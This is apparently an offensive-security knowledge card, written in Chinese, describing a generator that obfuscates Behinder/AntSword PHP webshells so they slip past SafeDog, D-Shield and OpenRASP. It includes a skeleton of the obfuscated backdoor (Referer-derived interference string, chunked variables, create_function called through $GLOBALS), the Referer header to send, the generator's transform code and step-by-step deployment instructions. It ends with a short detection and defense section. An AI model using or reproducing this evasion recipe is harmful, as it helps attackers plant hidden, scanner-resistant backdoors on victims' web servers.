---
id: web-php-rce-webshell-referer-interference-create-function-globals-evasion
title: PHP WebShell 免杀生成器：Referer 子域动态干扰字符 + 分片字符串 + create_function/$GLOBALS 间接调用，过安全狗/D盾/OpenRASP
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-referer-interference-create-function-globals
aliases:
- Referer 干扰字符免杀
- 动态干扰字符串 webshell
- 冰蝎免杀改进版
- 蚁剑免杀改进版
- create_function 分片免杀
- $GLOBALS 间接调用免杀
tags:
- php
- webshell
- av-bypass
- obfuscation
- referer
- dynamic-string
- create-function
- globals
- beholder
- antsword
- safedog
- d-shield
- openrasp
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V828
  verified_at: '2026-11-15T19:12:11+08:00'
  notes: 已对照原文全文与28张图（含11.gif动图）核对：生成器 add_interfere_str=sTr、每3字符插入干扰串、按80字符分片、随机三字母变量、str_replace($interfere_str,'',...)、create_function 拆名、$GLOBALS['k']('',$l)+$GLOBALS['bb']() 与原文代码一致；Referer 取 explode('.')[2] 与图19/26 的 jP 干扰串一致；冰蝎默认被安全狗/D盾3级/OpenRASP 检出、蚁剑默认被 D盾5级/OpenRASP 检出但安全狗放行，改进版两家均通过（图16-28）。已修正原稿『默认马则分别被检出』的过度概括，staging 与 knowledge 同步。Weevely 结构与既有 defense-forensics-custom-xor-gzip-php-webshell-traffic 卡同链，merge 跳过成立；其余 wiki 关联卡均存在。无受影响版本，未设 versions。未运行生成器或马。
---

# 一句话结论

把冰蝎/蚁剑的原始 PHP 马交给生成器处理：在每 3 个字符之间插入一段「干扰字符串」（运行时从请求 `Referer` 的子域取出，例如 `https://developer.mozilla.sTr.org/...` 取第 3 段 `sTr`），再按 80 字符切成随机变量分片拼接，运行时用 `str_replace($interfere_str,'',...)` 还原；`create_function` 的函数名同样用干扰字符串拆开，并通过 `$GLOBALS['k']('',$l)` 与 `$GLOBALS['bb']()` 间接调用。文件里既没有完整敏感字符串，也没有「解密结果直接当函数调用」的形态，原文实测改进版均通过安全狗、D盾与 OpenRASP；默认马中冰蝎被三家检出，蚁剑被 D盾（5 级可疑）与 OpenRASP 检出、安全狗放行。

# 原理

- **检测模型是字面/特征匹配**：安全狗、D盾、OpenRASP 的静态规则主要匹配 `eval`、`create_function`、`$_POST`、变量函数调用等完整字符串或组合形态。把敏感字符串每隔 3 个字符插入干扰串，文件中就不存在任何完整特征词；字符串被切成 80 字符一段存进随机变量，进一步打散长串特征。
- **干扰字符串不落盘、由请求头动态提供**：马开头执行 `$b=$_SERVER['HTTP_REFERER']; $c=explode('.',$b); $interfere_str=$c[2];`。只有带着同一 Referer（第 3 段等于干扰串）的请求才能还原代码；扫描器只读文件、不知道请求头，也就无法静态还原。攻击者客户端（冰蝎/蚁剑支持自定义请求头）每次连接时带上该 Referer 即可。
- **分片与拼接**：生成器对每个 80 字符块生成 `$随机三字母='<chunk>';`，最后 `$l=str_replace($interfere_str,'', $v1.$v2....);` 重新拼成完整 PHP 代码字符串。随机变量名让规则难以按固定变量名追踪数据流。
- **create_function 拆名**：`$k=str_replace($interfere_str,'','cre'.interfere.'at'.interfere.'e_fu'.interfere.'nc'.interfere.'tio'.interfere.'n')` 在运行时才拼出 `create_function`；文件里没有该函数名。再用 `$bb=$GLOBALS['k']('',$l); $GLOBALS["bb"]();` 调用：全局数组间接寻址切断了「字符串变量直接跟括号」的调用形态，静态规则难以把还原出的代码与函数调用关联起来，同时绕过对 `$X('',$D);$G()` 形态的启发式查杀。
- **为什么能执行**：`create_function('', $code)` 用空参数列表创建匿名函数，函数体就是还原出的整段 PHP；`$GLOBALS['k']` 取到该函数名后调用，逻辑与原马完全一致，冰蝎/蚁剑协议不受影响。
- **边界**：依赖 `create_function`（PHP 8.0 已移除，需换 `eval`/匿名函数或 `assert` 等）；依赖 PHP 把请求 Referer 原样放进 `$_SERVER['HTTP_REFERER']`；扫描器若做运行时行为检测（hook `create_function`/`eval`）仍可捕获。

# 触发条件

- 目标 PHP 版本支持 `create_function`（PHP < 8.0），且 Web 进程可执行上传的 PHP 文件。
- 攻击者能把生成的马写入目标 Web 目录（上传/写文件等初始 foothold）。
- 使用的客户端支持自定义 HTTP 请求头（冰蝎/蚁剑均可配置 Referer），且能保证请求带正确干扰串。
- 查杀产品以静态字符串/正则/文件扫描为主，未对 `create_function` 或动态调用做运行时 hook。

# 利用步骤

1. 用冰蝎/蚁剑生成原始 PHP 马（或使用其默认 shell），保存为 `shell.php`。
2. 运行生成器：设定干扰字符串（如 `sTr`）、插入间隔（默认每 3 字符）、分片长度（默认 80 字符）；生成器读取 shell、去掉 `<?php`/`?>`、每 3 字符插入干扰串、按 80 字符切块、生成随机变量与 `str_replace` 拼接语句、拆写 `create_function`，输出新马。
3. 上传生成的 PHP 马到目标。
4. 在客户端 HTTP 头中设置 `Referer: https://developer.mozilla.<干扰串>.org/testpage.html`（第 3 个点分段必须是干扰串，例如 `sTr`），连接并执行命令。
5. 用安全狗/D盾/OpenRASP 等扫描验证：默认马被检出，改进马按原文结果为通过。

# PoC

生成后的结构骨架（干扰串示例 `sTr`，分片变量名随机）：

```php
<?php
$b = $_SERVER['HTTP_REFERER'];
$c = explode('.', $b);
$interfere_str = $c[2];                  // Referer 第 3 段，例如 sTr
$KXT = 'cPlas...';                       // 每 3 字符插入干扰串后的分片，实际由生成器产生
$dlJ = '...';
// ... 更多随机变量分片
$l = str_replace($interfere_str, '', $KXT . $dlJ . /* ... */);
$k = str_replace($interfere_str, '', 'cre' . $interfere_str . 'at' . $interfere_str .
     'e_fu' . $interfere_str . 'nc' . $interfere_str . 'tio' . $interfere_str . 'n');
$bb = $GLOBALS['k']('', $l);              // create_function('', 还原出的PHP代码)
$GLOBALS['bb']();                         // 调用创建的匿名函数
?>
```

客户端请求头：

```http
Referer: https://developer.mozilla.sTr.org/testpage.html
```

生成器核心变换（Python 伪代码）：

```python
file = ''.join(open('shell.php').readlines()).replace("'", '"').replace('\n', '').replace('\t', '')
file = file.removeprefix('<?php').removesuffix('?>')
# 每 3 字符插入干扰串
chunks, rest = [], ''
for i, ch in enumerate(file):
    rest += ch
    if (i + 1) % 3 == 0:
        chunks.append(interfere.join(rest)); rest = ''
chunks.append(rest)
# 按 80 字符切块 -> 随机变量 -> 拼接 -> create_function 拆名 -> $GLOBALS 调用
```

未在本机运行生成器或马。

# 变体与关联

- Weevely 加密马的 XOR+Base64+gzip 结构与流量解密：[[defense-forensics-custom-xor-gzip-php-webshell-traffic]]（本文章上半部分分析的 `$k/$kh/$kf/$p` 同款结构已由该卡覆盖）。
- 其他 PHP WebShell 免杀：[[web-php-rce-godzilla-xor-base64-multiversion-scanner-bypass]]、[[web-php-rce-webshell-name-rebuild-callback-goto-multilayer]]、[[web-php-rce-webshell-callback-wrapper-variable-function-regex-bypass]]、[[web-php-rce-webshell-0o0o-nested-obfuscator-random-alphabet]]、[[web-php-rce-webshell-pack-hex-substr-param-encode]]、[[web-php-rce-webshell-railfence-function-name-helper-post]]、[[web-php-rce-webshell-junk-comment-nul-padding]]。
- 变体：干扰串来源可换成 Cookie/UA/自定义 GET 参数；插入间隔与分片长度可调；`create_function` 在 PHP 8 下改用 `eval` 或闭包；拼接可用 `implode`/数组下标/`sprintf` 替代点号。
- 同源思路：先分析 Weevely 的字符串拼接与 `str_replace` 混淆，再提炼为通用生成器——「先拆特征，再动态还原」是免杀的核心。

# 检测与防御

- **静态特征**：大量随机短变量名分别存放 40-80 字符字符串并用点号拼接；`str_replace` 的替换串来自 `$_SERVER['HTTP_REFERER']`/`explode('.', ...)`；`$GLOBALS['变量'](...)` 间接调用；`create_function` 被拆成多段字符串；文件开头读取 Referer 并取固定下标。
- **运行时**：hook `create_function`、`eval`、`assert` 及 `$GLOBALS` 动态调用；RASP 在 `create_function` 执行时检查函数体；监控异常 Referer（随机子域段）与上传目录中的 PHP 文件。
- **加固**：升级 PHP 8（移除 `create_function`）、`disable_functions` 禁用 `create_function`/`assert` 等；文件完整性监控与上传目录禁执行；WAF 对 Referer 与上传文件做关联分析，静态扫描器结合动态沙箱执行以还原 `str_replace` 后的代码。
- **应急**：发现疑似马时，用请求中的 Referer 段作为干扰串离线还原代码，再按 WEBSHELL 处置流程清理。
